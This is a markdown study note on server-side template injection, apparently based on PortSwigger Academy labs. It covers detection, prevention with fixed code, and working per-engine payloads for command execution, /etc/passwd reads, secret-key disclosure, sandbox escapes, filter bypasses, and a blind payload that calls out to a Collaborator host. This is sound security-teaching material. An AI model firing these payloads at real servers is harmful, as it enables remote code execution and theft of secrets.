# Server-side template injection (SSTI)

[Back to index](../README.md) | Source: PortSwigger Web Security Academy, *Server-side template injection*

Placeholders: `TARGET` is the vulnerable site and `COLLABORATOR` is your Burp Collaborator domain.

## Description

A template engine combines a fixed template with data to generate pages or emails. If user input becomes **part of the template** instead of being passed as data, the attacker can write template code that runs on the server. It often leads to remote code execution, or to reading files and secrets.

| Context | Vulnerable code | How to inject |
| --- | --- | --- |
| Plain text | `render("Hello " + name)` | Write a complete expression: `${7*7}` |
| Code | `render("Hello {{" + field + "}}")` | First close the expression: `x}}{{7*7}}` |

It is often confused with XSS, because the input is also reflected. Some sites allow certain users to edit templates on purpose, for example content editors.

## How to detect it

1. **Provoke an error** with characters from several engines. The error often gives the name of the engine:

```text
${{<%[%'"}}%\
```

2. **Text context:** send mathematical operations with different syntax and look for `49`.
3. **Code context:** if the parameter looks like a variable name (`user.name`):
   - `user.name<tag>` gives an error, or blank.
   - `user.name}}<tag>` shows the name and the tag: it is vulnerable.
4. The result may appear on **another page**, such as a comment.

**Identify the engine**

| Payload | Result | Engine |
| --- | --- | --- |
| `{{7*'7'}}` | `7777777` | Jinja2 or Tornado (both Python) |
| `{{7*'7'}}` | `49` | Twig |
| `<%= 7*7 %>` | `49` | ERB (Ruby) or EJS |
| `${7*7}` | `49` | Freemarker, Mako and others |
| `{{7*7}}` | Error that mentions Handlebars | Handlebars does not do operations |
| `{% debug %}` | Shows the context (in current versions, only with `DEBUG` on) | Django |

Do not trust a single result: several engines share syntax.

## How to fix or prevent it

1. **Never concatenate** user input in the template. Pass it as data.
2. Do not let users edit templates. If it is necessary, use an engine without logic, such as Mustache.
3. A sandbox helps, but there are often ways to escape.
4. Isolate the rendering in a container with minimum permissions and no secrets.

Vulnerable:

```python
return render_template_string("Hello " + request.args["name"])
```

Fixed:

```python
return render_template_string("Hello {{ name }}", name=request.args["name"])
```

If the user chooses a field, use an allowlist:

```python
FIELDS = {"name": user.name, "nickname": user.nickname}
display = FIELDS.get(request.form["display"], user.name)
```

## Techniques and payloads

**Method after detecting it:** read the documentation (syntax, "security" section, dangerous functions), look for known exploits, list the available objects, and only then build your own.

Use a harmless command, such as `id`, to prove execution.

### 1. ERB (Ruby), text context

```text
<%= 7*7 %>
<%= `id` %>
<%= File.open('/etc/passwd').read %>
```

URL-encoded: `/?message=<%25%3d+7*7+%25>`

Lab: Basic server-side template injection (Practitioner)

### 2. Tornado (Python), code context

**When:** a preference sends the name of a variable, for example `user.nickname`.

**Identify:** `user.name}}{{7*7}}` shows `Alice49}}` in your comment.

```text
user.name}}{% import os %}{{os.popen('id').read()
```

The final `}}` is left out because the original template already adds it.

Lab: Basic server-side template injection (code context) (Practitioner)

### 3. Freemarker (Java)

**When:** you can edit templates with `${...}`.

**Identify:** `${foobar}` gives an error that mentions FreeMarker. The documentation warns about the `new()` function.

```text
<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}
```

Lab: Server-side template injection using documentation (Practitioner)

### 4. Unknown engine with a public exploit

**When:** the error identifies the engine, but its syntax does not allow operations. A typical example is **Handlebars** (Node.js).

Search for "ENGINE server-side template injection". The known Handlebars exploit gets the function constructor through `string.sub`, and passes it this code:

```javascript
return require('child_process').execSync('id').toString();
```

The reusable part is the process: **error > name > documented exploit > change the command**. Recent versions of Handlebars block this access.

Lab: Server-side template injection in an unknown language with a documented exploit (Practitioner)

### 5. Read secrets when you cannot run code

**When:** the engine is limited, but has access to application objects. Example with Django:

```text
{% debug %}
{{settings.SECRET_KEY}}
```

`settings` is available only if the application passes it to the template. With that key you may be able to forge sessions and signed data.

Lab: Server-side template injection with information disclosure via user-supplied objects (Practitioner)

### 6. Escape from a sandbox

**When:** Freemarker blocks `new()`, but you have access to an object of the application.

**Identify:** `${product.getClass()}` works. From there, chain methods until you reach one that reads files:

```text
${product.getClass().getProtectionDomain().getCodeSource().getLocation().toURI().resolve('/etc/passwd').toURL().openStream().readAllBytes()?join(" ")}
```

The result is decimal numbers. To convert them:

```bash
echo "114 111 111 116" | awk '{for(i=1;i<=NF;i++) printf "%c", $i}'
```

Lab: Server-side template injection in a sandboxed environment (Expert)

### 7. Use the application's own objects

**When:** the engine is well protected, but the developer exposes objects such as `user`.

**Identify:** errors in other functions reveal method names and paths. For example, a photo upload error may show `user.setPhoto()` and a path to the code.

```text
user.setPhoto('/etc/passwd','image/jpg')
```

Afterwards, requesting the photo returns the file. Read the source code with the same method and look for more functions, such as those that delete files. **Care:** calling unknown methods can cause damage.

Lab: Server-side template injection with a custom exploit (Expert)

## Beyond the Academy

Additions that do not come from the Academy.

### More payloads by engine

| Engine | Payload |
| --- | --- |
| Jinja2 | `{{cycler.__init__.__globals__.os.popen('id').read()}}` |
| Jinja2 (Flask) | `{{config.items()}}` |
| Twig 1 | `{{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("id")}}` |
| Twig 2 and 3 | `{{['id']\|filter('system')}}` |
| Smarty 3 and 4, without a security policy | `{system('id')}` |
| Mako | `${self.module.cache.util.os.popen('id').read()}` |
| Spring (Thymeleaf) | `${T(java.lang.Runtime).getRuntime().exec('id')}` (runs the command, but does not show its output). The wrapper depends on the context: see below |
| Velocity | `#set($x='')$x.class.forName('java.lang.Runtime')` as the start of the chain |
| Razor (.NET) | `@(7*7)` |
| Pug | `#{7*7}` |

**Thymeleaf** does not evaluate a bare `${...}` in the text of a template. Choose the form by where your input lands:

| Context | Form |
| --- | --- |
| Inside an attribute such as `th:text` | `${...}` |
| Text of the template | `[[${...}]]` |
| View name returned by a Spring controller | `__${...}__::.x` |

Recent versions restrict expressions such as `T(...)` in some of these contexts, so a blocked payload does not rule out the injection.

### Where to look

- Emails with your name, invoices and PDFs.
- Marketing and notification editors ("Hello {{ first_name }}").
- Error pages that show the path.
- Names of files, projects or teams used in templates.

### Blind SSTI

If you do not see the result, use a delay or Collaborator:

```text
{{cycler.__init__.__globals__.os.popen('sleep 5').read()}}
{{cycler.__init__.__globals__.os.popen('nslookup COLLABORATOR').read()}}
```

### Jinja2 filters

If `_` is blocked, but `.` is allowed, read the name from another parameter:

```text
{{lipsum[request.args.g]}}      with ?g=__globals__
```

If both `.` and `_` are blocked:

```text
{{request|attr('application')|attr('\x5f\x5fglobals\x5f\x5f')}}      start of a chain
{{lipsum['\x5f\x5fglobals\x5f\x5f']['os']['popen']('id')['read']()}}
```

### Tools

`SSTImap` and `tplmap` automate identification. Review what they send: they can run commands.

### Avoiding false positives

- `{{7*7}}` = `49` can also come from the **browser** (AngularJS, Vue). Look at the raw response in Burp: if you see `{{7*7}}`, it is client-side template injection.
- Use unusual operations such as `{{1337*7331}}`, because `49` may appear by chance.

## Review questions

Self-check questions on the causes, limits and defences of this topic. Click one to see its answer.

<details>
<summary><code>{{7*7}}</code> shows <code>49</code> in the browser. How can server-side and client-side injection be told apart?</summary>

Look at the raw HTTP response. If it already contains `49`, the server evaluated the expression. If it contains `{{7*7}}`, a framework such as AngularJS did it in the browser, and the impact is similar to XSS.

</details>

<details>
<summary>Why is escaping HTML characters not a fix?</summary>

The engine evaluates the expression on the server before any output is encoded, and a payload such as `{{7*7}}` has no HTML characters. The input must be passed as data to a fixed template, so that it never becomes part of the code.

</details>

<details>
<summary>What impact remains when code execution is not possible?</summary>

The template can still access the objects that the application passes to it. That may include secrets such as a signing key, which allows forging sessions, or methods that read files or change data.

</details>

<details>
<summary>Why is a sandbox a weak main defence?</summary>

It must block every route from the exposed objects to a dangerous function, and one method that was not considered is enough. Each object that the developer adds opens new routes. An engine without logic, together with isolation of the rendering process, gives a smaller surface.

</details>

## References

- [Server-Side Template Injection: RCE for the Modern Web App](https://portswigger.net/research/server-side-template-injection)
